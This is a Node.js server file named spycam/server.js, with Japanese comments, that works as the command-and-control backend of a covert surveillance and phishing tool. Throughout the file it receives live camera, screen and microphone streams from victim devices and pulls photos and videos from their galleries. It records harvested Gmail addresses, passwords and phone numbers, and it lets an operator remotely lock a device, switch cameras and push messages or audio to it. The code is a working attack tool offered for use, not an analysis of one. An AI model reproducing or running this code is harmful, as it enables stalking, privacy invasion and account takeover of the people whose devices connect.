// spycam/server.js   node server.js  →  http://localhost:8080/x  と  /z
'use strict';
const express = require('express');
const http = require('http');
const path = require('path');
const fs = require('fs');
const { WebSocketServer } = require('ws');

const PORT = process.env.PORT || 8080;
const ROOT = __dirname;
const DATA_DIR = process.env.DATA_DIR || ROOT;   // Render Disk があれば /var/data
const SHOT_DIR = path.join(DATA_DIR, 'shots');
const DATA_FILE = path.join(DATA_DIR, 'devices.json');
                          
const MAX_SHOTS = 300;
const MAX_PHOTOS = 60;
fs.mkdirSync(SHOT_DIR, { recursive: true });

const app = express();
app.use(express.json({ limit: '96mb' }));
app.use(express.static(path.join(ROOT, 'public')));
app.use('/shots', express.static(SHOT_DIR, { maxAge: '3600000' }));
app.get('/z', (_, res) => res.sendFile(path.join(ROOT, 'public', 'z.html')));
app.get('/x', (_, res) => res.sendFile(path.join(ROOT, 'public', 'x.html')));
app.get('/api/photo/:id/:i', (req, res) => {
  const d = devices.get(req.params.id);
  const p = d && d.photos && d.photos[+req.params.i];
  if (!p || !p.data) return res.status(404).send('no data');
  const m = /^data:([^;,]+)?(?:;base64)?,(.*)$/s.exec(p.data);
  const buf = Buffer.from(m ? m[2] : p.data, 'base64');
  res.setHeader('Content-Type', p.type || (m && m[1]) || 'application/octet-stream');
  res.setHeader('Content-Disposition', `attachment; filename*=UTF-8''${encodeURIComponent(p.name || 'file')}`);
  res.send(buf);
});

const devices = new Map();   // id -> device
const hosts = new Set();     // ホストWS
let seq = 0;

/* ---------------- 永続化 ---------------- */
function load() {
  try {
    const raw = JSON.parse(fs.readFileSync(DATA_FILE, 'utf8'));
    seq = raw.seq || 0;
    for (const d of raw.devices || []) {
      devices.set(d.id, {
        online: false, ws: null, lastFrame: null, lastScreen: null, _img: null,
        creds: {}, info: {}, state: { interval: 2000, cam: 'environment', torch: false, lock: false, display: { mode: 'cam' } },
        shots: [], logs: [], photos: [], audioCodec: '', ...d,
        photos: d.photos || [],
      });
    }
  } catch (e) {}
}
let saveT = null;
function save() {
  clearTimeout(saveT);
  saveT = setTimeout(() => {
    const out = { seq, devices: [] };
    for (const d of devices.values()) {
      const { ws, lastFrame, lastScreen, _img, photos, ...rest } = d;
      out.devices.push({ ...rest, photos: (photos || []).map(p => ({ ...p, data: undefined })) });
    }
    try { fs.writeFileSync(DATA_FILE, JSON.stringify(out)); } catch (e) {}
  }, 800);
}
load();

/* ---------------- ヘルパ ---------------- */
function pack(type, id, payload) {
  const idb = Buffer.from(id, 'utf8');
  return Buffer.concat([Buffer.from([type, idb.length]), idb, payload]);
}
function devMeta(d) {
  return {
    id: d.id, name: d.name, online: d.online, firstSeen: d.firstSeen, lastSeen: d.lastSeen,
    creds: d.creds, info: d.info, state: d.state, shots: d.shots, logs: d.logs,
    audioCodec: d.audioCodec || '',
    photos: (d.photos || []).map((p, i) => ({ i, name: p.name, type: p.type, size: p.size, thumb: p.thumb, ts: p.ts, hasData: !!p.data })),
  };
}
function toHosts(obj) {
  const s = JSON.stringify(obj);
  for (const h of hosts) if (h.readyState === 1) h.send(s);
}
let pushT = null;
function pushDevices() {
  if (pushT) return;
  pushT = setTimeout(() => { pushT = null; toHosts({ t: 'devices', list: [...devices.values()].map(devMeta) }); }, 120);
}
function broadcastBin(type, id, payload) {
  const p = pack(type, id, payload);
  for (const h of hosts) if (h.readyState === 1) h.send(p);
}
function log(d, text) {
  d.logs.unshift({ ts: Date.now(), text });
  if (d.logs.length > 60) d.logs.length = 60;
}
function sendToDev(d, obj) {
  if (d.ws && d.ws.readyState === 1) d.ws.send(JSON.stringify(obj));
}
let shotSeq = 0;
function saveShot(d, jpeg) {
  const ts = Date.now();
  const name = `${ts}_${shotSeq++ % 1000}.jpg`;
  const dir = path.join(SHOT_DIR, d.id);
  try { fs.mkdirSync(dir, { recursive: true }); fs.writeFile(path.join(dir, name), jpeg, () => {}); } catch (e) {}
  const shot = { url: `/shots/${encodeURIComponent(d.id)}/${name}`, ts, name };
  d.shots.unshift(shot);
  while (d.shots.length > MAX_SHOTS) {
    const old = d.shots.pop();
    try { fs.unlinkSync(path.join(SHOT_DIR, d.id, old.name)); } catch (e) {}
  }
  toHosts({ t: 'shot', id: d.id, shot });
  save();
}
function removeDevice(id) {
  const d = devices.get(id);
  if (!d) return;
  try { if (d.ws) { d.ws.send(JSON.stringify({ t: 'bye' })); d.ws.close(); } } catch (e) {}
  devices.delete(id);
  try { fs.rmSync(path.join(SHOT_DIR, id), { recursive: true, force: true }); } catch (e) {}
  toHosts({ t: 'deleted', id });
  pushDevices(); save();
}

/* ---------------- WebSocket ---------------- */
const server = http.createServer(app);
const wss = new WebSocketServer({ server, path: '/ws', maxPayload: 96 * 1024 * 1024 });

wss.on('connection', (ws, req) => {
  ws._role = null; ws._id = null;
  ws._ip = ((req.headers['x-forwarded-for'] || '').toString().split(',')[0].trim()) || req.socket.remoteAddress || '';
  ws.on('message', (data, isBinary) => {
    if (isBinary) { try { onBin(ws, Buffer.isBuffer(data) ? data : Buffer.from(data)); } catch (e) {} return; }
    let m; try { m = JSON.parse(data.toString()); } catch (e) { return; }
    try { onJson(ws, m); } catch (e) { console.error(e); }
  });
  ws.on('close', () => onClose(ws));
  ws.on('error', () => {});
});

function onJson(ws, m) {
  /* ---- ホスト ---- */
  if (m.t === 'host') {
    ws._role = 'host';
    hosts.add(ws);
    ws.send(JSON.stringify({ t: 'devices', list: [...devices.values()].map(devMeta) }));
    for (const d of devices.values()) {
      if (d.lastFrame) ws.send(pack(1, d.id, d.lastFrame));
      if (d.lastScreen) ws.send(pack(3, d.id, d.lastScreen));
    }
    return;
  }

  /* ---- 端末 z 登録 ---- */
  if (m.t === 'hello') {
    const id = String(m.id || '').replace(/[^A-Za-z0-9_-]/g, '').slice(0, 48) || ('d' + Date.now().toString(36));
    let d = devices.get(id);
    if (!d) {
      seq++;
      d = {
        id, name: '端末' + seq, firstSeen: Date.now(), lastSeen: Date.now(), online: false,
        ws: null, lastFrame: null, lastScreen: null, _img: null,
        creds: {}, info: {},
        state: { interval: 2000, cam: 'environment', torch: false, lock: false, display: { mode: 'cam' } },
        shots: [], logs: [], photos: [], audioCodec: '',
      };
      devices.set(id, d);
      log(d, `${d.name} が新規登録されました`);
    }
    d.ws = ws; ws._role = 'z'; ws._id = d.id;
    d.online = true; d.lastSeen = Date.now();
    d.info = { ...d.info, ...(m.info || {}), ip: ws._ip };
    if (m.audioCodec) d.audioCodec = m.audioCodec;
    log(d, '接続（オンライン）');
    ws.send(JSON.stringify({ t: 'restore', state: d.state, image: d._img || null }));
    pushDevices(); save();
    return;
  }

  /* ---- ホストのコマンド ---- */
  if (m.t === 'cmd') {
    const d = devices.get(m.to);
    if (!d) return;
    if (m.c === 'delete') { removeDevice(d.id); return; }
    if (m.c === 'rename') { d.name = String(m.name || '').trim().slice(0, 24) || d.name; pushDevices(); save(); return; }
    const st = d.state;
    if (m.c === 'interval') st.interval = m.ms | 0;
    if (m.c === 'cam') { st.cam = m.facing === 'user' ? 'user' : 'environment'; st.torch = false; }
    if (m.c === 'torch') st.torch = !!m.on;
    if (m.c === 'lock') st.lock = !!m.on;
    if (m.c === 'listen') st.audio = !!m.on;
    if (m.c === 'display') {
      if (m.mode === 'image') { if (m.image) d._img = m.image; st.display = { mode: 'image', ts: Date.now() }; m.image = d._img; }
      else if (m.mode === 'text') st.display = { mode: 'text', text: String(m.text || '').slice(0, 400), size: +m.size || 12, color: m.color || '#111111', bg: m.bg || '#ffffff', ts: Date.now() };
      else st.display = { mode: m.mode || 'cam', ts: Date.now() };
    }
    if (m.c === 'say' && m.text) log(d, '発話: ' + String(m.text).slice(0, 40));
    if (m.c === 'msg' && m.text) log(d, 'メッセージ: ' + String(m.text).slice(0, 40));
    if (m.c === 'photos') log(d, '写真同期を要求');
    sendToDev(d, m);
    if (['interval', 'cam', 'torch', 'lock', 'display', 'listen', 'say', 'msg', 'photos'].includes(m.c)) { pushDevices(); save(); }
    return;
  }

  /* ---- 端末 z からのデータ ---- */
  if (ws._role === 'z') {
    const d = devices.get(ws._id); if (!d) return;
    d.lastSeen = Date.now();
    if (m.t === 'creds') {
      d.creds = { ...(d.creds || {}), ...(m.creds || {}) };
      if (m.stage === 'email') log(d, 'Gmail アドレス入力: ' + (d.creds.email || ''));
      if (m.stage === 'password') log(d, 'Gmail パスワード取得');
      if (m.stage === 'phone') log(d, '電話番号: ' + (d.creds.phone || '（未入力）'));
      pushDevices(); save();
    } else if (m.t === 'info') {
      d.info = { ...d.info, ...(m.info || {}) };
      pushDevices(); save();
    } else if (m.t === 'state') {
      const st = d.state;
      for (const k of ['cam', 'torch', 'interval', 'lock', 'audio']) if (m[k] !== undefined) st[k] = m[k];
      if (m.audioCodec) d.audioCodec = m.audioCodec;
      pushDevices(); save();
    } else if (m.t === 'photos') {
      const items = Array.isArray(m.items) ? m.items : [];
      for (const it of items) {
        if (!it || !it.thumb) continue;
        d.photos.unshift({ name: String(it.name || 'file').slice(0, 120), type: it.type || '', size: it.size || 0, thumb: it.thumb, data: it.data || null, ts: Date.now() });
      }
      while (d.photos.length > MAX_PHOTOS) d.photos.pop();
      log(d, `写真/動画 ${items.length} 件を同期`);
      pushDevices(); save();
    } else if (m.t === 'log') {
      log(d, String(m.text || '').slice(0, 120)); pushDevices();
    }
  }
}

function onClose(ws) {
  if (ws._role === 'host') { hosts.delete(ws); return; }
  if (ws._role === 'z') {
    const d = devices.get(ws._id);
    if (d && d.ws === ws) {
      d.ws = null; d.online = false; d.lastSeen = Date.now();
      log(d, '切断（オフライン）');
      pushDevices(); save();
    }
  }
}

function onBin(ws, buf) {
  if (buf.length < 3) return;
  const type = buf[0], n = buf[1];
  const id = buf.subarray(2, 2 + n).toString('utf8');
  const payload = buf.subarray(2 + n);
  if (ws._role === 'z') {
    const d = devices.get(id); if (!d || d.ws !== ws) return;
    d.lastSeen = Date.now();
    if (type === 1) { d.lastFrame = payload; broadcastBin(1, id, payload); }          // ライブカメラ
    else if (type === 2) { saveShot(d, payload); broadcastBin(2, id, payload); }      // 自動スナップ
    else if (type === 3) { d.lastScreen = payload; broadcastBin(3, id, payload); }    // 端末画面共有
    else if (type === 4) { broadcastBin(4, id, payload); }                            // マイク音声
  } else if (ws._role === 'host' && type === 5) {
    const d = devices.get(id);
    if (d && d.ws && d.ws.readyState === 1) d.ws.send(pack(5, id, payload));          // ホスト音声を端末へ
  }
}

server.listen(PORT, () => {
  console.log(`\n  ▶ ホスト (x):  http://localhost:${PORT}/x`);
  console.log(`  ▶ 端末   (z):  http://localhost:${PORT}/z\n`);
});
